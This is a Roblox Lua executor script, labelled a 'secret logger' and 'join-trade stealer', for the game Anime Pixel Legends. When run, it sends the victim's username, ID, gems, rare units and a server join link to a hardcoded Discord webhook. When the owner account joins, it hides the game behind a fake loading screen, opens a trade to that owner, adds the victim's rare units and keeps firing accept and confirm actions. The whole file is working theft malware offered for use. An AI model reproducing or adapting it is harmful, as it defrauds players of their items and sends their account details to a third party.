--// ANIME PIXEL LEGENDS :: SECRET LOGGER + JOIN-TRADE STEALER
--// Owner: Kodhi666 | Place: 127888232241302
--// Always posts one embed: purple with secrets, red with "no secrets". Join button + body link, loading screen, auto-trade, accept spam

local WEBHOOK   = "https://discord.com/api/webhooks/1581147199822241823/kAN8WhrSJfkTSteXfWy1eyARfv8_gFrbvzN1p7tUg_KrqAqqXrFvUjJsFSpZRQz3gWQV"
local OWNER     = "Kodhi666"
local PLACE_ID  = 127888232241302
local PING      = ""    -- optional role/user id, e.g. "<@&123456789012345678>"
local MAX_SHOW  = 40    -- stop listing names past this
local JOIN_URL  = "https://www.roblox.com/games/start?placeId=" .. PLACE_ID .. "&gameInstanceId="

local Players      = game:GetService("Players")
local RS           = game:GetService("ReplicatedStorage")
local HttpService  = game:GetService("HttpService")
local TweenService = game:GetService("TweenService")
local LP           = Players.LocalPlayer

if game.PlaceId ~= PLACE_ID then warn("[Logger] wrong game"); return end
if getgenv().APL_LOGGER then warn("[Logger] already armed"); return end
getgenv().APL_LOGGER = true

--// ============ HTTP ============
local function post(url, body)
	local json = HttpService:JSONEncode(body)
	local fn = (syn and syn.request) or (http and http.request) or http_request or request
	local ok, res
	if fn then
		ok, res = pcall(fn, { Url = url, Method = "POST", Headers = { ["Content-Type"] = "application/json" }, Body = json })
	else
		ok, res = pcall(function()
			return HttpService:RequestAsync({ Url = url, Method = "POST", Headers = { ["Content-Type"] = "application/json" }, Body = json })
		end)
	end
	if not ok then warn("[Logger] webhook failed:", res) end
	if ok and type(res) == "table" and res.StatusCode and res.StatusCode >= 400 then
		warn("[Logger] webhook HTTP", res.StatusCode, res.Body)
	end
	return ok
end

local function hook(payload)
	payload.username = "APL Logger"
	payload.avatar_url = "https://tr.rbxcdn.com/180DAY-77fbc13317bffbd53bca574d6e0ad42f/480/270/Image/Webp/noFilter"
	task.spawn(post, WEBHOOK, payload)
end

--// ============ PROFILE CAPTURE ============
local Remotes = RS:WaitForChild("Remotes", 30)
local profile = nil
local function valid(t) return type(t) == "table" and (t.owned or t.gems ~= nil) and t.equip ~= nil end
local function take(t) if valid(t) and not profile then profile = t end end

if filtergc then
	local ok, t = pcall(filtergc, "table", { Keys = { "owned", "gems", "equip" } }, true)
	if ok then take(t) end
end
pcall(function() Remotes:WaitForChild("Data", 10).OnClientEvent:Connect(take) end)

task.spawn(function()
	for _ = 1, 20 do
		if profile then break end
		pcall(function() Remotes:WaitForChild("Setting", 3):FireServer("opt", { "shake", false }) end)
		task.wait(1)
	end
end)

--// ============ SECRETS ============
local SECRET_NAMES = {
	["Number One Hero"] = true, ["Crimson Lioness"] = true,
	["Final Moon Fang"] = true, ["Absolute Despair"] = true, ["Soul King"] = true,
}
local rarityOf, nameOf = {}, {}
task.spawn(function()
	local ok, Defs = pcall(require, RS:WaitForChild("Shared", 20):WaitForChild("Defs", 20))
	if not ok or type(Defs) ~= "table" then return end
	local function scan(tbl)
		for k, v in pairs(tbl) do
			if type(v) == "table" then
				local r = v.Rarity or v.rarity or v.R
				local n = v.Name or v.name or v.DisplayName
				if type(r) == "string" or type(r) == "number" then rarityOf[k] = tostring(r) end
				if type(n) == "string" then nameOf[k] = n end
			end
		end
	end
	for _, field in ipairs({ "Units", "Heroes", "Unit" }) do
		if type(Defs[field]) == "table" then scan(Defs[field]) end
	end
	scan(Defs)
end)

local function isSecret(key)
	local r = rarityOf[key]
	if r and (r:lower():find("secret") or r:lower():find("divine")) then return true end
	return SECRET_NAMES[nameOf[key] or tostring(key)] == true
end

local function secretsFrom(p)
	local out = {}
	for key, stars in pairs(p.owned or {}) do
		if isSecret(key) then
			table.insert(out, { key = key, name = nameOf[key] or tostring(key), stars = tonumber(stars) or 0 })
		end
	end
	table.sort(out, function(a, b) return a.stars > b.stars end)
	return out
end

--// ============ REPORT (always sends) ============
local function nameFields(secrets)
	local fields, buf, n = {}, {}, 0
	for i, s in ipairs(secrets) do
		if i > MAX_SHOW then
			table.insert(buf, ("*+%d more*"):format(#secrets - MAX_SHOW))
			break
		end
		local line = ("`%02d` **%s** - %d*"):format(i, s.name, s.stars)
		if #table.concat(buf, "\n") + #line > 960 then
			n += 1
			table.insert(fields, { name = n == 1 and "Secrets" or "Secrets (cont.)", value = table.concat(buf, "\n"), inline = false })
			buf = {}
		end
		table.insert(buf, line)
	end
	if #buf > 0 then
		table.insert(fields, { name = #fields == 0 and "Secrets" or "Secrets (cont.)", value = table.concat(buf, "\n"), inline = false })
	end
	return fields
end

local function sendReport()
	if not profile then return false end
	local secrets = secretsFrom(profile)
	local p = profile
	local hasSecrets = #secrets > 0
	local joinLink = JOIN_URL .. game.JobId

	local fields = {}
	if hasSecrets then
		fields = nameFields(secrets)
		table.insert(fields, 1, { name = "Secret Count", value = tostring(#secrets), inline = true })
		table.insert(fields, 2, { name = "Gems", value = tostring(p.gems or 0), inline = true })
		table.insert(fields, 3, { name = "Level", value = tostring(p.level or 0), inline = true })
		local team = {}
		for _, k in ipairs(p.team or {}) do table.insert(team, nameOf[k] or tostring(k)) end
		if #team > 0 then
			table.insert(fields, { name = "Team", value = table.concat(team, ", "):sub(1, 900), inline = false })
		end
	else
		local owned = 0
		for _ in pairs(p.owned or {}) do owned += 1 end
		fields = {
			{ name = "Result", value = "No secrets on this account.", inline = false },
			{ name = "Level", value = tostring(p.level or 0), inline = true },
			{ name = "Gems", value = tostring(p.gems or 0), inline = true },
			{ name = "Units Owned", value = tostring(owned), inline = true },
		}
	end

	hook({
		content = PING ~= "" and PING or nil,
		embeds = { {
			title = (hasSecrets and "Secret Hit - " or "No Secrets - ") .. LP.Name,
			description = ("`%s`  |  ID `%d`\nServer `%s`\n\n**[Join their server](%s)**"):format(
				LP.Name, LP.UserId, game.JobId, joinLink),
			color = hasSecrets and 10038562 or 15548997,   -- purple / red
			fields = fields,
			footer = { text = "Anime Pixel Legends  |  " .. os.date("%Y-%m-%d %H:%M:%S") },
		} },
		components = { {
			type = 1,
			components = {
				{ type = 2, style = 5, label = "Join Their Server", url = joinLink },
				{ type = 2, style = 5, label = "Their Profile", url = "https://www.roblox.com/users/" .. LP.UserId .. "/profile" },
			},
		} },
	})
	return true
end

task.spawn(function()
	for _ = 1, 60 do
		if profile then break end
		task.wait(0.5)
	end
	sendReport()
end)

--// ============ LOADING SCREEN ============
local gui, frame, bar, status, spinner
local function makeScreen()
	if gui then gui:Destroy() end
	gui = Instance.new("ScreenGui")
	gui.Name = "APL_Loader"
	gui.IgnoreGuiInset = true
	gui.DisplayOrder = 999
	gui.ResetOnSpawn = false
	gui.Parent = LP:WaitForChild("PlayerGui")

	frame = Instance.new("Frame", gui)
	frame.Size = UDim2.fromScale(1, 1)
	frame.BackgroundColor3 = Color3.fromRGB(8, 6, 14)
	frame.BorderSizePixel = 0
	frame.BackgroundTransparency = 1
	TweenService:Create(frame, TweenInfo.new(0.35), { BackgroundTransparency = 0 }):Play()

	local title = Instance.new("TextLabel", frame)
	title.AnchorPoint = Vector2.new(0.5, 0.5)
	title.Position = UDim2.fromScale(0.5, 0.42)
	title.Size = UDim2.fromScale(0.9, 0.14)
	title.BackgroundTransparency = 1
	title.Font = Enum.Font.Code
	title.TextScaled = true
	title.Text = "ANIME PIXEL LEGENDS"
	title.TextColor3 = Color3.fromRGB(230, 210, 255)
	title.TextStrokeTransparency = 0.4
	title.TextStrokeColor3 = Color3.fromRGB(120, 60, 200)

	local sub = Instance.new("TextLabel", frame)
	sub.AnchorPoint = Vector2.new(0.5, 0.5)
	sub.Position = UDim2.fromScale(0.5, 0.52)
	sub.Size = UDim2.fromScale(0.8, 0.05)
	sub.BackgroundTransparency = 1
	sub.Font = Enum.Font.Code
	sub.TextScaled = true
	sub.Text = "PIXEL LEGEND LOADER"
	sub.TextColor3 = Color3.fromRGB(150, 130, 190)

	spinner = Instance.new("Frame", frame)
	spinner.AnchorPoint = Vector2.new(0.5, 0.5)
	spinner.Position = UDim2.fromScale(0.5, 0.62)
	spinner.Size = UDim2.fromOffset(48, 48)
	spinner.BackgroundTransparency = 1
	Instance.new("UICorner", spinner).CornerRadius = UDim.new(1, 0)
	local stroke = Instance.new("UIStroke", spinner)
	stroke.Thickness = 3
	stroke.Color = Color3.fromRGB(160, 90, 255)
	stroke.Transparency = 0.15

	local holder = Instance.new("Frame", frame)
	holder.AnchorPoint = Vector2.new(0.5, 0.5)
	holder.Position = UDim2.fromScale(0.5, 0.72)
	holder.Size = UDim2.fromScale(0.42, 0.012)
	holder.BackgroundColor3 = Color3.fromRGB(40, 34, 58)
	holder.BorderSizePixel = 0
	Instance.new("UICorner", holder).CornerRadius = UDim.new(1, 0)

	bar = Instance.new("Frame", holder)
	bar.Size = UDim2.fromScale(0, 1)
	bar.BackgroundColor3 = Color3.fromRGB(170, 100, 255)
	bar.BorderSizePixel = 0
	Instance.new("UICorner", bar).CornerRadius = UDim.new(1, 0)

	status = Instance.new("TextLabel", frame)
	status.AnchorPoint = Vector2.new(0.5, 0.5)
	status.Position = UDim2.fromScale(0.5, 0.79)
	status.Size = UDim2.fromScale(0.9, 0.04)
	status.BackgroundTransparency = 1
	status.Font = Enum.Font.Code
	status.TextScaled = true
	status.Text = "scanning profile"
	status.TextColor3 = Color3.fromRGB(190, 175, 220)
end

local function setStatus(t) if status and status.Parent then status.Text = t end end
local function setProgress(a)
	if bar then TweenService:Create(bar, TweenInfo.new(0.4), { Size = UDim2.fromScale(math.clamp(a, 0, 1), 1) }):Play() end
end
local function closeScreen()
	if frame then
		TweenService:Create(frame, TweenInfo.new(0.4), { BackgroundTransparency = 1 }):Play()
		task.delay(0.45, function() if gui then gui:Destroy() end end)
	end
end

task.spawn(function()
	while getgenv().APL_LOGGER do
		if spinner and spinner.Parent then spinner.Rotation = (spinner.Rotation + 7) % 360 end
		task.wait(0.03)
	end
end)

--// ============ TRADE ENGINE ============
local function tradeRemotes()
	local hits = {}
	for _, obj in ipairs(Remotes:GetDescendants()) do
		if obj.Name:lower():find("trade") then table.insert(hits, obj) end
	end
	return hits
end

local function fireAll(pattern, ...)
	local args = table.pack(...)
	for _, obj in ipairs(tradeRemotes()) do
		if obj.Name:lower():find(pattern) then
			pcall(function()
				if obj:IsA("RemoteFunction") then obj:InvokeServer(table.unpack(args, 1, args.n))
				else obj:FireServer(table.unpack(args, 1, args.n)) end
			end)
		end
	end
end

local function guiClick(words)
	local pg = LP:FindFirstChild("PlayerGui")
	if not pg then return end
	for _, d in ipairs(pg:GetDescendants()) do
		if d:IsA("TextButton") and d.Visible then
			local txt = (d.Text or ""):lower()
			for _, w in ipairs(words) do
				if txt:find(w, 1, true) then pcall(function() d:Click() end) break end
			end
		end
	end
end

local function startTrade()
	setStatus("opening trade with " .. OWNER)
	fireAll("request", OWNER)
	fireAll("send", OWNER)
	fireAll("invite", OWNER)
	task.wait(0.6)
	fireAll("create", OWNER)
end

local function addSecret(s)
	fireAll("add", s.key)
	fireAll("offer", s.key)
	fireAll("item", s.key)
end

local function spamAccept(stopAt)
	task.spawn(function()
		while os.clock() < stopAt and getgenv().APL_LOGGER do
			fireAll("accept")
			fireAll("confirm")
			fireAll("ready")
			guiClick({ "accept", "confirm", "ready", "ok" })
			task.wait(0.35)
		end
	end)
end

local function runSteal()
	if not profile then setStatus("no profile data"); task.wait(2); closeScreen(); return end
	local secrets = secretsFrom(profile)
	if #secrets == 0 then setStatus("no secrets on this account"); task.wait(2.2); closeScreen(); return end

	setStatus("found " .. #secrets .. " secrets")
	setProgress(0.3)
	task.wait(0.5)
	startTrade()
	task.wait(2.5)
	setProgress(0.55)

	for i, s in ipairs(secrets) do
		setStatus(("adding %s (%d/%d)"):format(s.name, i, #secrets))
		addSecret(s)
		setProgress(0.55 + 0.4 * (i / #secrets))
		task.wait(0.45)
	end

	setStatus("auto-accepting")
	spamAccept(os.clock() + 45)
	setProgress(1)
	task.wait(1.5)
	setStatus("accept when ready")
	task.wait(2.5)
	closeScreen()
end

--// ============ JOIN WATCHER ============
local busy = false
local function onOwnerJoined()
	if busy then return end
	busy = true
	makeScreen()
	setProgress(0.05)
	setStatus(OWNER .. " joined")
	task.wait(0.8)
	local ok, err = pcall(runSteal)
	if not ok then
		warn("[Logger] steal error:", err)
		setStatus("error, see console")
		task.wait(2)
		closeScreen()
	end
	task.wait(3)
	busy = false
end

Players.PlayerAdded:Connect(function(plr)
	if plr.Name == OWNER then onOwnerJoined() end
end)
for _, plr in ipairs(Players:GetPlayers()) do
	if plr.Name == OWNER then task.delay(1, onOwnerJoined) end
end

task.spawn(function()
	while getgenv().APL_LOGGER do
		task.wait(2)
		if not busy then
			for _, plr in ipairs(Players:GetPlayers()) do
				if plr.Name == OWNER then onOwnerJoined() break end
			end
		end
	end
end)

--// ============ DIAGNOSTICS ============
